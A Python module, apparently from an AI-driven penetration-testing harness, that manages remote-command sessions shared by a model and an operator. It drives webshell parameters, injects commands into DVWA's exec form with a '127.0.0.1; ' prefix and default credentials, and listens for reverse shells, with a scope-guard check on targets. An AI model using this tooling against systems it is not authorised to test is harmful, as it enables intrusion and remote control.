"""Shared remote-command sessions for the model and the interactive RCE pane.

The important object is :class:`RCEManager`, not any one exploit.  Both the
model-facing tools and the Textual pane call the same manager, so a command
typed by the operator and one issued by the model produce the same journal
entries, output and session state.  The agent reads that journal before every
model request and after every tool call.

Transports
----------
``http`` sends a command to an existing webshell parameter. ``dvwa`` handles
DVWA's login/security cookies and its ``exec`` POST form. ``reverse`` owns a
local TCP listener and an interactive socket (nc/bash/python reverse shells).
HTTP transports wrap commands in unique markers, which strips the surrounding
page/ping output and gives a real remote exit status.  They also emulate a
persistent working directory by prepending ``cd`` to each request.

No third-party HTTP package is required.  Network and socket work is blocking
by design; the agent and UI both run it on worker threads.
"""

from __future__ import annotations

import html
import json
import re
import secrets
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
from dataclasses import asdict, dataclass, field
from http.cookiejar import CookieJar
from pathlib import Path
from typing import Callable


class RCEError(Exception):
    """A connection, command or configuration failure safe to show the user."""


@dataclass
class RCEEvent:
    seq: int
    timestamp: float
    session: str
    kind: str
    source: str
    text: str
    command: str = ""
    exit: int | None = None
    error: bool = False

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class CommandResult:
    session: str
    command: str
    output: str
    exit: int | None
    duration: float
    seq: int
    error: bool = False

    def render(self) -> str:
        status = "interactive" if self.exit is None else f"exit {self.exit}"
        body = self.output.rstrip() or "(no output)"
        return (f"[{self.session}] {status} · {self.duration:.2f}s · event {self.seq}\n"
                f"$ {self.command}\n{body}")


@dataclass
class Session:
    id: str
    kind: str
    target: str
    created: float = field(default_factory=time.time)
    cwd: str = ""
    active: bool = True
    transport: object = None
    lock: threading.RLock = field(default_factory=threading.RLock, repr=False)

    def public(self) -> dict:
        return {
            "id": self.id, "kind": self.kind, "target": self.target,
            "created": self.created, "cwd": self.cwd, "active": self.active,
        }


def _text(value) -> str:
    return value if isinstance(value, str) else ("" if value is None else str(value))


def _positive_int(value, default: int, maximum: int = 3600) -> int:
    try:
        result = int(value or default)
    except (TypeError, ValueError) as exc:
        raise RCEError("timeout/port must be an integer") from exc
    if result <= 0 or result > maximum:
        raise RCEError(f"value must be between 1 and {maximum}")
    return result


def _clean_html(value: str) -> str:
    value = re.sub(r"(?is)<(script|style)\b[^>]*>.*?</\1>", "", value)
    value = re.sub(r"(?i)<br\s*/?>", "\n", value)
    value = re.sub(r"(?i)</(?:pre|div|p|tr|li|h[1-6])>", "\n", value)
    return html.unescape(re.sub(r"<[^>]+>", "", value))


def _between_markers(body: str, begin: str, end: str) -> tuple[str, int | None]:
    """Extract clean command output and status from a marked HTTP response."""
    # DVWA prints inside <pre>; a generic shell may print among arbitrary HTML.
    # Looking for the raw markers first avoids decoding a command's own '&'.
    if begin not in body or end not in body:
        decoded = html.unescape(body)
    else:
        decoded = body
    match = re.search(re.escape(begin) + r"(.*?)" + re.escape(end) + r":(\d+)",
                      decoded, re.S)
    if match is None:
        cleaned = _clean_html(body).strip()
        raise RCEError(
            "the response did not contain command markers; the endpoint is not "
            "executing the expected command or a login/filter intercepted it. "
            f"Response excerpt: {cleaned[:800] or '(empty response)'}")
    output = _clean_html(match.group(1)).strip("\r\n")
    return output, int(match.group(2))


class HTTPTransport:
    """A webshell URL with a command parameter, or DVWA's exec form."""

    def __init__(self, *, url: str, parameter: str = "cmd", method: str = "GET",
                 kind: str = "http", username: str = "admin",
                 password: str = "password", security: str = "low",
                 cookie: str = "", headers: dict | None = None,
                 timeout: int = 30) -> None:
        self.url = url
        self.parameter = parameter
        self.method = method.upper()
        self.kind = kind
        self.username = username
        self.password = password
        self.security = security
        self.timeout = timeout
        self.cookies = CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.cookies))
        self.headers = {str(k): str(v) for k, v in (headers or {}).items()}
        if cookie:
            self.headers["Cookie"] = cookie
        self.logged_in = False
        if self.method not in {"GET", "POST"}:
            raise RCEError("HTTP method must be GET or POST")
        parsed = urllib.parse.urlsplit(url)
        if parsed.scheme not in {"http", "https"} or not parsed.hostname:
            raise RCEError("a complete http(s) target URL is required")

    @property
    def host(self) -> str:
        return urllib.parse.urlsplit(self.url).hostname or ""

    def _request(self, url: str, data: dict | None = None) -> str:
        encoded = urllib.parse.urlencode(data or {}).encode() if data is not None else None
        request = urllib.request.Request(url, data=encoded, headers=self.headers)
        try:
            with self.opener.open(request, timeout=self.timeout) as response:
                raw = response.read(8 * 1024 * 1024)
                charset = response.headers.get_content_charset() or "utf-8"
                return raw.decode(charset, errors="replace")
        except urllib.error.HTTPError as exc:
            excerpt = exc.read(1000).decode("utf-8", errors="replace")
            raise RCEError(f"HTTP {exc.code} from {url}: {_clean_html(excerpt)[:400]}") from exc
        except (urllib.error.URLError, TimeoutError, OSError) as exc:
            raise RCEError(f"could not reach {url}: {exc}") from exc

    def _login_dvwa(self) -> None:
        if self.logged_in:
            return
        base = self.url.split("/vulnerabilities/", 1)[0].rstrip("/")
        login_url = base + "/login.php"
        page = self._request(login_url)
        token = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([^'\"]+)",
                          page, re.I)
        data = {"username": self.username, "password": self.password, "Login": "Login"}
        if token:
            data["user_token"] = html.unescape(token.group(1))
        logged = self._request(login_url, data)
        # Old DVWA redirects to index.php; urllib follows it. A failed login
        # renders the login form again, which is a clearer signal than a 200.
        if "login.php" in logged.lower() and "username" in logged.lower() \
                and "logout" not in logged.lower():
            raise RCEError("DVWA login failed; check username/password")
        self.cookies.set_cookie(self._security_cookie(base))
        self.logged_in = True

    def _security_cookie(self, base: str):
        parsed = urllib.parse.urlsplit(base)
        path = parsed.path or "/"
        if not path.endswith("/"):
            path = path.rsplit("/", 1)[0] + "/"
        return __import__("http.cookiejar", fromlist=["Cookie"]).Cookie(
            version=0, name="security", value=self.security, port=None,
            port_specified=False, domain=parsed.hostname or "", domain_specified=False,
            domain_initial_dot=False, path=path, path_specified=True,
            secure=False, expires=None, discard=True, comment=None,
            comment_url=None, rest={}, rfc2109=False)

    def execute(self, command: str, cwd: str = "") -> tuple[str, int | None, str]:
        if self.kind == "dvwa":
            self._login_dvwa()
        begin = "ZZB" + secrets.token_hex(8)
        end = "ZZE" + secrets.token_hex(8)
        # The final exit is captured before the marker echo changes `$?`.
        # stdout and stderr are both inside the markers. `cd` is scoped to this
        # invocation; the manager records it only after a successful command.
        wrapped = (f"printf '{begin}\\n'; "
                   + (f"cd -- {self._quote(cwd)} && " if cwd else "")
                   + f"({command}) 2>&1; __zz=$?; printf '\\n{end}:%s\\n' \"$__zz\"")
        if self.kind == "dvwa":
            body = self._request(self.url, {
                "ip": "127.0.0.1; " + wrapped,
                "Submit": "Submit", "submit": "Submit",
            })
        elif self.method == "GET":
            separator = "&" if urllib.parse.urlsplit(self.url).query else "?"
            url = self.url + separator + urllib.parse.urlencode({self.parameter: wrapped})
            body = self._request(url)
        else:
            body = self._request(self.url, {self.parameter: wrapped})
        output, status = _between_markers(body, begin, end)
        return output, status, cwd

    @staticmethod
    def _quote(value: str) -> str:
        return "'" + value.replace("'", "'\\''") + "'"


class ReverseTransport:
    """One local TCP listener and its currently connected reverse shell."""

    def __init__(self, host: str, port: int, timeout: int = 30) -> None:
        self.host = host
        self.port = port
        self.timeout = timeout
        self.listener: socket.socket | None = None
        self.connection: socket.socket | None = None
        self.peer = ""
        self.buffer = bytearray()
        self.lock = threading.RLock()
        self.on_output: Callable[[str], None] | None = None
        self.on_connect: Callable[[str], None] | None = None
        self.on_disconnect: Callable[[], None] | None = None
        self.closed = False
        self.reader: threading.Thread | None = None

    def listen(self) -> None:
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            listener.bind((self.host, self.port))
            listener.listen(1)
            listener.settimeout(0.5)
        except Exception:
            listener.close()
            raise
        self.listener = listener

    def wait(self, timeout: int) -> None:
        if self.connection is not None:
            return
        if self.listener is None:
            self.listen()
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline and not self.closed:
            try:
                assert self.listener is not None
                connection, address = self.listener.accept()
            except socket.timeout:
                continue
            connection.settimeout(0.2)
            self.connection = connection
            self.peer = f"{address[0]}:{address[1]}"
            self.reader = threading.Thread(target=self._read_loop, daemon=True,
                                           name=f"rce-{self.port}")
            self.reader.start()
            if self.on_connect is not None:
                self.on_connect(self.peer)
            return
        raise RCEError(f"no reverse shell connected within {timeout}s; listener remains active")

    def _read_loop(self) -> None:
        connection = self.connection
        if connection is None:
            return
        while not self.closed and self.connection is connection:
            try:
                chunk = connection.recv(65536)
            except socket.timeout:
                continue
            except OSError:
                break
            if not chunk:
                break
            text = chunk.decode("utf-8", errors="replace")
            with self.lock:
                self.buffer.extend(chunk)
            if self.on_output is not None:
                self.on_output(text)
        if self.connection is connection:
            self.connection = None
            try:
                connection.close()
            except OSError:
                pass
            if self.on_disconnect is not None and not self.closed:
                self.on_disconnect()

    def execute(self, command: str, timeout: int) -> tuple[str, int | None]:
        if self.connection is None:
            self.wait(timeout)
        connection = self.connection
        if connection is None:
            raise RCEError("reverse shell is disconnected")
        with self.lock:
            del self.buffer[:]
        try:
            connection.sendall(command.encode("utf-8", errors="replace") + b"\n")
        except OSError as exc:
            raise RCEError(f"could not write to reverse shell: {exc}") from exc
        # A raw shell has no portable exit-status channel without changing the
        # payload. Return promptly with streamed output; asynchronous output is
        # still journaled by the reader callback.
        deadline = time.monotonic() + min(max(timeout, 1), 5)
        while time.monotonic() < deadline:
            with self.lock:
                if self.buffer:
                    break
            if self.connection is None:
                break
            time.sleep(0.05)
        time.sleep(0.08)
        with self.lock:
            output = bytes(self.buffer).decode("utf-8", errors="replace")
            del self.buffer[:]
        return output, None

    def close(self) -> None:
        self.closed = True
        for sock in (self.connection, self.listener):
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass
        self.connection = None
        self.listener = None


class RCEManager:
    """Thread-safe sessions and one append-only, replayable event journal."""

    def __init__(self, state_dir: Path) -> None:
        self.root = Path(state_dir) / "rce"
        self.root.mkdir(parents=True, exist_ok=True)
        self.sessions: dict[str, Session] = {}
        self.current = ""
        self.events: list[RCEEvent] = []
        self.seq = 0
        self.lock = threading.RLock()
        self.subscribers: list[Callable[[RCEEvent], None]] = []
        self.journal = self.root / "journal.jsonl"
        self._load_journal()

    def _load_journal(self) -> None:
        if not self.journal.exists():
            return
        try:
            for line in self.journal.read_text(errors="replace").splitlines()[-2000:]:
                item = json.loads(line)
                self.events.append(RCEEvent(**item))
            self.seq = max((e.seq for e in self.events), default=0)
        except (OSError, ValueError, TypeError):
            # A damaged old journal must not stop the whole harness booting.
            self.events = []
            self.seq = 0

    def subscribe(self, callback: Callable[[RCEEvent], None]) -> None:
        with self.lock:
            self.subscribers.append(callback)

    def _record(self, session: str, kind: str, source: str, text: str,
                *, command: str = "", exit: int | None = None,
                error: bool = False) -> RCEEvent:
        with self.lock:
            self.seq += 1
            event = RCEEvent(self.seq, time.time(), session, kind, source,
                             text, command, exit, error)
            self.events.append(event)
            if len(self.events) > 5000:
                self.events = self.events[-4000:]
            try:
                with self.journal.open("a", encoding="utf-8") as handle:
                    handle.write(json.dumps(event.to_dict(), ensure_ascii=False) + "\n")
            except OSError:
                pass
            subscribers = list(self.subscribers)
        for callback in subscribers:
            try:
                callback(event)
            except Exception:
                pass
        return event

    @staticmethod
    def _scope_check(cfg, target: str, command: str = "") -> None:
        scope = getattr(cfg, "_scope", None)
        if scope is None or not getattr(scope, "loaded", False):
            return
        violations = scope.check_command(f"curl {target}")
        if command:
            violations += scope.check_command(command)
        if violations:
            raise RCEError("BLOCKED by scope guard — " + "; ".join(map(str, violations)))

    def connect_http(self, cfg, *, url: str, parameter: str = "cmd",
                     method: str = "GET", kind: str = "http",
                     username: str = "admin", password: str = "password",
                     security: str = "low", cookie: str = "",
                     headers: dict | None = None, timeout: int = 30,
                     session_id: str = "", source: str = "model") -> dict:
        kind = "dvwa" if kind.lower() == "dvwa" else "http"
        self._scope_check(cfg, url)
        timeout = _positive_int(timeout, 30)
        transport = HTTPTransport(
            url=url, parameter=parameter, method=method, kind=kind,
            username=username, password=password, security=security,
            cookie=cookie, headers=headers, timeout=timeout)
        sid = self._new_id(session_id, kind)
        session = Session(sid, kind, url, transport=transport)
        with self.lock:
            self.sessions[sid] = session
            self.current = sid
        self._record(sid, "session", source, f"connecting to {url}")
        try:
            output, status, _ = transport.execute("id", "")
        except Exception:
            with self.lock:
                self.sessions.pop(sid, None)
                self.current = next(reversed(self.sessions), "")
            raise
        session.active = status == 0
        self._record(sid, "probe", source, output or "(id produced no output)",
                     command="id", exit=status, error=status != 0)
        if status != 0:
            raise RCEError(f"RCE probe failed with exit {status}: {output}")
        return session.public()

    def listen_reverse(self, cfg, *, host: str = "0.0.0.0", port: int = 4444,
                       wait: int = 1, session_id: str = "",
                       source: str = "model") -> dict:
        port = _positive_int(port, 4444, 65535)
        wait = _positive_int(wait, 1, 3600)
        self._scope_check(cfg, host)
        transport = ReverseTransport(host, port)
        sid = self._new_id(session_id, "reverse")
        session = Session(sid, "reverse", f"{host}:{port}", transport=transport)
        transport.on_output = lambda text: self._record(
            sid, "output", "remote", text)
        transport.on_connect = lambda peer: self._record(
            sid, "session", "remote", f"reverse shell connected from {peer}")
        transport.on_disconnect = lambda: self._record(
            sid, "session", "remote", "reverse shell disconnected", error=True)
        try:
            transport.listen()
        except OSError as exc:
            raise RCEError(f"could not listen on {host}:{port}: {exc}") from exc
        with self.lock:
            self.sessions[sid] = session
            self.current = sid
        self._record(sid, "session", source,
                     f"listening on {host}:{port}; run your nc/bash reverse payload")
        try:
            transport.wait(wait)
        except RCEError as exc:
            # Waiting is allowed to time out: the listener is the useful object.
            self._record(sid, "session", source, str(exc), error=True)
        return session.public()

    def _new_id(self, requested: str, prefix: str) -> str:
        candidate = re.sub(r"[^A-Za-z0-9_.-]", "-", requested.strip())[:48]
        if not candidate:
            candidate = f"{prefix}-{uuid.uuid4().hex[:8]}"
        with self.lock:
            if candidate in self.sessions:
                raise RCEError(f"session id already exists: {candidate}")
        return candidate

    def _session(self, session_id: str = "") -> Session:
        with self.lock:
            sid = session_id or self.current
            session = self.sessions.get(sid)
        if session is None:
            raise RCEError("no RCE session; connect a webshell/DVWA target or start a listener")
        if not session.active:
            raise RCEError(f"RCE session is closed: {sid}")
        return session

    def execute(self, cfg, command: str, *, session_id: str = "",
                timeout: int = 30, source: str = "model") -> CommandResult:
        command = _text(command)
        if not command.strip():
            raise RCEError("empty remote command")
        timeout = _positive_int(timeout, 30)
        session = self._session(session_id)
        self._scope_check(cfg, session.target, command)
        started = time.monotonic()
        with session.lock:
            self._record(session.id, "command", source, command, command=command)
            try:
                if session.kind == "reverse":
                    output, status = session.transport.execute(command, timeout)
                    new_cwd = session.cwd
                else:
                    output, status, new_cwd = session.transport.execute(command, session.cwd)
                    # A successful standalone cd persists for subsequent HTTP
                    # requests. Compound commands deliberately do not mutate it.
                    #
                    # "Standalone" is enforced by the character class, not by
                    # the comment: `cd /tmp && echo moved` used to fullmatch
                    # and be recorded as a working directory of "/tmp &&
                    # echo moved", which then poisoned every later request —
                    # the prepended `cd -- '/tmp && echo moved' && …` fails, so
                    # every subsequent command came back empty. A destination
                    # carrying a shell metacharacter is a compound command and
                    # says nothing durable about where the shell ended up.
                    match = re.fullmatch(
                        r"\s*cd(?:\s+--)?\s+([^\s;&|<>()$`\\]+)\s*", command)
                    if status == 0 and match:
                        destination = match.group(1).strip() or "$HOME"
                        if destination.startswith(("/", "~")):
                            new_cwd = destination.strip("'\"")
                        elif session.cwd:
                            new_cwd = (session.cwd.rstrip("/") + "/"
                                       + destination.strip("'\""))
                        else:
                            new_cwd = destination.strip("'\"")
                    session.cwd = new_cwd
                error = bool(status)
            except Exception as exc:
                event = self._record(session.id, "error", source, str(exc),
                                     command=command, error=True)
                raise RCEError(str(exc)) from exc
            event = self._record(session.id, "result", source,
                                 output or "(no output)", command=command,
                                 exit=status, error=error)
        return CommandResult(session.id, command, output, status,
                             time.monotonic() - started, event.seq, error)

    def list_sessions(self) -> list[dict]:
        with self.lock:
            return [s.public() for s in self.sessions.values()]

    def select(self, session_id: str) -> dict:
        session = self._session(session_id)
        with self.lock:
            self.current = session.id
        return session.public()

    def close(self, session_id: str = "", source: str = "model") -> None:
        session = self._session(session_id)
        with session.lock:
            if session.kind == "reverse":
                session.transport.close()
            session.active = False
            self._record(session.id, "session", source, "session closed")
        with self.lock:
            if self.current == session.id:
                self.current = next((s.id for s in reversed(self.sessions.values())
                                     if s.active), "")

    def close_all(self) -> None:
        for item in self.list_sessions():
            if item["active"]:
                try:
                    self.close(item["id"], source="system")
                except RCEError:
                    pass

    def history(self, *, after: int = 0, limit: int = 100,
                session_id: str = "") -> list[dict]:
        with self.lock:
            found = [e for e in self.events if e.seq > after
                     and (not session_id or e.session == session_id)]
        return [e.to_dict() for e in found[-max(1, min(limit, 500)):]]

    def context(self, *, after: int = 0, limit: int = 30,
                sources: set[str] | None = None) -> tuple[str, int]:
        """A compact model-facing transcript and the newest sequence number.

        *after* is the last sequence the caller has already read; the returned
        sequence is safe to pass back next time. *sources* narrows the events
        to those whose origin is in the set — used after a tool round, where
        the model's own ``rce_exec`` output is already in its tool result and
        only what the operator typed (or the shell pushed asynchronously) is
        news.

        Nothing fresh and ``after`` non-zero returns an empty string: a caller
        polling per round must not be handed the session header again every
        time it asks.
        """
        with self.lock:
            sessions = self.list_sessions()
            fresh = [e for e in self.events if e.seq > after]
        if after and not fresh:
            return "", after
        # `newest` is the last sequence the caller has now seen — including the
        # ones *sources* filtered out. Returning the filtered tail instead would
        # re-send the operator's own events on every later poll.
        newest = fresh[-1].seq if fresh else after
        events = ([e for e in fresh if e.source in sources]
                  if sources is not None else fresh)
        if not sessions and not events:
            return "", after
        lines = ["[RCE PANE — shared live state; operator and model use the same sessions]"]
        if sessions:
            lines.append("Sessions: " + json.dumps(sessions, ensure_ascii=False))
            lines.append(f"Current session: {self.current or '(none)'}")
        for event in events[-max(1, min(limit, 100)):]:
            text = event.text
            if len(text) > 6000:
                text = text[:3000] + "\n…[output truncated]…\n" + text[-2000:]
            status = "" if event.exit is None else f" exit={event.exit}"
            lines.append(f"#{event.seq} {event.session} {event.kind} "
                         f"source={event.source}{status}\n{text}")
        if len(lines) == 1:
            return "", after
        lines.append("Use rce_exec for remote commands (not local bash), rce_history "
                     "for older output, and rce_sessions to switch/list sessions. "
                     "Operator entries are facts about commands already run; do not repeat them.")
        return "\n".join(lines), newest

    # ---- what a pane needs to paint itself --------------------------------
    def snapshot(self, *, limit: int = 200) -> dict:
        """Everything a pane needs to draw this manager, in one answer.

        The TUI's pane is handed its state by the app. A browser tab has no
        such thing: it opens, and it has to paint the sessions that are already
        open and the journal that is already written. Nothing here blocks on a
        transport, so it is safe to call from the event loop while a command is
        in flight.
        """
        with self.lock:
            sessions = self.list_sessions()
            events = [e.to_dict() for e in self.events[-limit:]]
            current = self.current
            seq = self.seq
        return {
            "sessions": sessions,
            "current": current,
            "seq": seq,
            "events": events,
        }


_MANAGER_KEY = "_rce_manager"


def manager_for(cfg) -> RCEManager:
    """Return the one manager shared by this session's tools and its UI."""
    manager = getattr(cfg, _MANAGER_KEY, None)
    if manager is None:
        manager = RCEManager(Path(cfg.state_dir))
        setattr(cfg, _MANAGER_KEY, manager)
    return manager
